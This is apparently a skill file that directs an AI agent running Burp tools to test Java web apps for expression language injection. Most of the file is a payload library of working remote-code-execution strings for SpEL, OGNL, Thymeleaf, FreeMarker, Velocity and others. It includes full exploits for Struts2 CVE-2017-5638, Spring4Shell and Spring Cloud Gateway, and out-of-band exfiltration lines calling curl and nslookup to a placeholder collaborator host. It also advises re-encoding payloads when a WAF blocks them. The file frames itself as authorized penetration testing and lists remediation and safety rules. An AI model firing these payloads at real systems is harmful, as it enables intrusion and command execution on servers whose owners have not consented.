---
skill: expression-language-injection
name: Expression Language Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-917, CWE-94]
tags: [vapt, injection, el, spel, ognl, jsp, template]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions, url_encode]
inputs: [target, endpoints, parameter, framework_hint]
outputs: [findings.json, poc/, evidence/]
---

# Expression Language Injection

## Purpose
Detect injection into server-side expression languages — SpEL (Spring),
OGNL (Struts2), MVEL, JSP EL, Thymeleaf, FreeMarker, Velocity, Groovy,
Aviator, JEXL — leading to RCE.

## When to Use
- Java apps (Spring, Struts2, JSF, JSP, Thymeleaf, FreeMarker).
- Parameters used in templates, sort expressions, filter expressions,
  or message formatting.
- Struts2 action parameters (historical OGNL RCEs).
- Spring Data REST sort/filter parameters.
- Any app where user input is used in `@Value`, SpEL, or template rendering.
- Error messages mentioning `SpEL`, `OGNL`, `MVEL`, `FreeMarker`,
  `Thymeleaf`, `ELException`, `OgnlException`.

## Preconditions & Signals
- Error messages containing expression language syntax.
- Reflection of `${7*7}` → `49`.
- Parameters used in sort/filter expressions.
- Framework-specific endpoints (`/actuator`, Struts2 actions).
- Template rendering of user input (e.g., "welcome {name}").

## Agent Workflow
1. **Identify EL context** — via errors, framework detection, or param
   names (`sort`, `filter`, `expr`, `q`, `template`, `message`).
2. **Baseline** — `{{7*7}}`, `${7*7}`, `#{7*7}`, `%{7*7}` — check for
   `49` in response.
3. **Framework fingerprint** — different syntaxes reveal the engine:
   - `${...}` → JSP EL / SpEL / FreeMarker
   - `#{...}` → JSF / SpEL / OGNL
   - `{{...}}` → Thymeleaf / Handlebars
   - `*{...}` → Thymeleaf selection
   - `%{...}` → OGNL / Struts2
   - `@{...}` → Thymeleaf link
4. **Sandbox probe** — test basic arithmetic, string ops, then object
   access (`${"".getClass()}`).
5. **RCE probe** — `Runtime.exec`, `ProcessBuilder`, `ScriptEngine`,
   `getClass().forName(...)`.
6. **OOB probe** — if RCE blocked, use DNS/HTTP via `URL.openStream()`,
   `Runtime.exec("curl ...")`.
7. **Confirm** — capture command output or callback.
8. **Evidence** — request/response, execution proof.

## Payload Library

**Math probes (fingerprint)**
```
${7*7}
#{7*7}
{{7*7}}
%{7*7}
*{7*7}
@{7*7}
${7*'7'}
```

**SpEL — Spring**
```
${7*7}
${T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','id'})}
${T(java.lang.Runtime).getRuntime().exec('curl http://COLLAB/x')}
${new java.lang.ProcessBuilder('id').start()}
${T(java.lang.Runtime).getRuntime().exec('id').getInputStream()}
${T(java.lang.System).getenv()}
${T(java.lang.System).getProperty('user.dir')}
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id').getInputStream().readAllBytes()}
```

**SpEL — Spring Data REST (CVE-2017-8046 style)**
```
PATCH /users/1
Content-Type: application/json-patch+json

[{"op":"replace","path":"T(java.lang.Runtime).getRuntime().exec('id')","value":"x"}]
```

**SpEL — Spring Cloud Function (CVE-2022-22963)**
```
POST /functionRouter
spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec('id')
```

**SpEL — Spring4Shell (CVE-2022-22965)**
```
class.module.classLoader.resources.context.parent.pipeline.first.pattern=%{c2}i
class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT
class.module.classLoader.resources.context.parent.pipeline.first.prefix=tomcatwar
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```

**OGNL — Struts2**
```
%{7*7}
%{#a=7*7}
%{(#_='multipart/form-data')}
%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test','OK')}
%{#a=(new java.lang.ProcessBuilder('id')).start()}
%{#a=(new java.lang.ProcessBuilder('id')).start().getInputStream()}
%{(#rt=@java.lang.Runtime@getRuntime().exec('id'))}
%{(#rt=@java.lang.Runtime@getRuntime().exec('id')).(#out=#rt.getInputStream())}
```

**Struts2 — CVE-2017-5638 (Content-Type OGNL)**
```http
Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

**Struts2 — CVE-2018-11776 (URL OGNL)**
```
/struts2-showcase/$%7B7*7%7D/actionChain1.action
```

**MVEL**
```
@java.lang.Runtime@getRuntime().exec('id')
Runtime.getRuntime().exec('id')
```

**JSP EL / JSF**
```
${7*7}
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
${pageContext.request.getSession().setAttribute('x','y')}
${facesContext.externalContext.response.writer.print('x')}
```

**Thymeleaf**
```
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('id')}__
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).next()}__
[[${7*7}]]
[( ${7*7} )]
${T(java.lang.System).getenv()}
```

**Thymeleaf — CVE-2021-43466 (view name injection)**
```
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
```

**FreeMarker**
```
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
${"freemarker.template.utility.Execute"?new()("id")}
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>${ ob("java.lang.ProcessBuilder","id").start() }
<#assign classLoader=object?api.class.getClassLoader()>...
```

**Velocity**
```
#set($x='')##
#set($rt=$x.class.forName('java.lang.Runtime'))##
#set($chr=$x.class.forName('java.lang.Character'))##
#set($str=$x.class.forName('java.lang.String'))##
#set($ex=$rt.getRuntime().exec('id'))##
$ex.waitFor()##
#set($out=$ex.getInputStream())##
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end##
```

**Groovy**
```
${"".execute().text}
${new ProcessBuilder('id').start().text}
${this.class.forName('java.lang.Runtime').getRuntime().exec('id').text}
```

**Spring Boot actuator / env (CVE-2022-22947 SpEL)**
```
POST /actuator/gateway/routes/hack
Content-Type: application/json

{
  "id": "hack",
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "Result",
      "value": "#{new java.lang.String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()))}"
    }
  }],
  "uri": "http://example.com",
  "order": 0
}
```

**JEXL**
```
${''.class.forName('java.lang.Runtime').getRuntime().exec('id')}
${new('java.lang.ProcessBuilder','id').start()}
```

**OOB exfil (via EL)**
```
${T(java.lang.Runtime).getRuntime().exec('curl http://COLLAB/x')}
${T(java.lang.Runtime).getRuntime().exec('nslookup COLLAB')}
${''.getClass().forName('java.net.URL').getConstructor(''.getClass()).newInstance('http://COLLAB/x').openStream()}
```

**Read command output back**
```
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).next()}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter("\\A").next()}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `${7*7}` returns `49` | EL injection confirmed |
| `id` output in response | RCE confirmed |
| OOB callback | Blind RCE confirmed |
| EL error message | Injection point confirmed |

## False Positives
- Payload reflected but not evaluated.
- Sandbox blocks class access (still confirmed if arithmetic works).
- WAF blocks payload — retry with encoding.
- Template engine escapes by default — try `${...}` variants.

## Burp MCP Hooks
- `send_http1_request` for each payload.
- `get_proxy_history` for response diffing.
- `set_active_editor_contents` for Repeater; also useful for the JSON
  body of Spring Boot actuator / Spring Data REST probes.
- `send_burp_collaborator` for OOB; `get_burp_collaborator_interactions`
  to confirm.
- `url_encode` for encoding payloads.

## Reporting
Endpoint, parameter, EL engine, payload, execution proof (output /
callback), impact (RCE), CVSS (critical).

## Remediation
- Never evaluate user input as EL.
- Use safe string formatting, not expression evaluation.
- Whitelist allowed expressions.
- Upgrade frameworks (Spring, Struts2, Thymeleaf, FreeMarker).
- Disable EL evaluation in template engines where possible.
- Sandbox with SecurityManager (deprecated) or run in a restricted JVM.
- Patch Spring4Shell (CVE-2022-22965), Spring Cloud Function
  (CVE-2022-22963), Struts2 CVEs.
- WAF as defence-in-depth.
- Disable actuator gateway if unused.

## Safety & Rules
- Authorized scope only.
- Do not run destructive commands.
- Use harmless proof: `id`, `whoami`, `hostname`, `curl COLLAB`.
- Stop at proof of RCE; do not pivot.
- Do not exfiltrate real data.
- Cap OOB callbacks; rate-limit.
- Log every request.

## References
- OWASP: "Expression Language Injection"
- CWE-917 / CWE-94
- PortSwigger: "Server-side template injection"
- CVE-2022-22965 (Spring4Shell)
- CVE-2022-22963 (Spring Cloud Function)
- CVE-2017-5638, CVE-2018-11776 (Struts2)
- CVE-2021-43466 (Thymeleaf)